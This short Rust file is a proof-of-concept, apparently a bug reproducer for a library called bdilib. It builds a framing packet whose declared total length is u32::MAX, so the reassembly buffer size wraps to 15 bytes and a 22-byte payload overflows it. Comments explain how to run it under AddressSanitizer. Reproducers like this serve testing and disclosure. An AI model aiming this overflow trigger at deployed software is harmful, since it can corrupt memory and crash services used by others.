//! PoC: FRAG_FIRST with total_length = u32::MAX overflows the reassembly
//! allocation (wraps to 15 bytes) then copies a larger payload into it.
//!
//! Run under ASan:
//!   RUSTFLAGS="-Zsanitizer=address" cargo +nightly run -Zbuild-std \
//!     --target x86_64-unknown-linux-gnu --example poc_framing_overflow
//!
//! Or simply:
//!   cargo run --example poc_framing_overflow
//! (may abort / segfault without ASan)

use bdilib::framing::{self, FF_FRAG_FIRST};
use bdilib::Context;

fn main() {
    let mut frame = Vec::new();
    let payload = vec![0x41u8; 22];
    // total_length = u32::MAX → needed = MAX.wrapping_add(16) == 15
    framing::encode_frame(FF_FRAG_FIRST, 0, 0, u32::MAX, &payload, &mut frame);

    let mut ctx = Context::new();
    let _ = ctx.feed(&frame);
    let _ = ctx.flush();
    println!("survived (no sanitizer?)");
}
